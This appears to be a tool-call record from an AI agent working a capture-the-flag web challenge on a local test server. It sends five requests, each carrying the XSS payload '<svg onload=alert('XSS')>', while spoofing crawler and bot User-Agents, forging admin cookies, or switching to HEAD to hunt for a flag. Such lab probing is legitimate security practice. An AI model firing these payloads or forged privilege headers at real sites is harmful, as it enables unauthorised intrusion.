# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"f4_ua_googlebot","params":{"headers":{"User-Agent":"Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"},"keyword":"flag","method":"GET","query":{"name":"\u003csvg onload=alert('XSS')\u003e"},"timeout":10,"url":"http://127.0.0.1:33087/page"},"reason":"单变量：Googlebot UA 是否触发 flag 分支","tool_name":"do_http_request"},{"identifier":"f4_ua_headless","params":{"headers":{"User-Agent":"Mozilla/5.0 HeadlessChrome/120.0.0.0"},"keyword":"flag","method":"GET","query":{"name":"\u003csvg onload=alert('XSS')\u003e"},"timeout":10,"url":"http://127.0.0.1:33087/page"},"reason":"单变量：HeadlessChrome UA","tool_name":"do_http_request"},{"identifier":"f4_ua_adminbot","params":{"headers":{"User-Agent":"AdminBot/1.0"},"keyword":"flag","method":"GET","query":{"name":"\u003csvg onload=alert('XSS')\u003e"},"timeout":10,"url":"http://127.0.0.1:33087/page"},"reason":"单变量：AdminBot UA","tool_name":"do_http_request"},{"identifier":"f4_cookie_admin","params":{"headers":{"Cookie":"admin=1; role=admin; flag=1"},"keyword":"flag","method":"GET","query":{"name":"\u003csvg onload=alert('XSS')\u003e"},"timeout":10,"url":"http://127.0.0.1:33087/page"},"reason":"单变量：管理员 cookie 是否影响响应","tool_name":"do_http_request"},{"identifier":"f4_head_method","params":{"keyword":"flag","method":"HEAD","query":{"name":"\u003csvg onload=alert('XSS')\u003e"},"timeout":10,"url":"http://127.0.0.1:33087/page"},"reason":"单变量：HEAD 请求头是否返回额外信息","tool_name":"do_http_request"}],"identifier":"f4_ua_cookie_probe"}
```

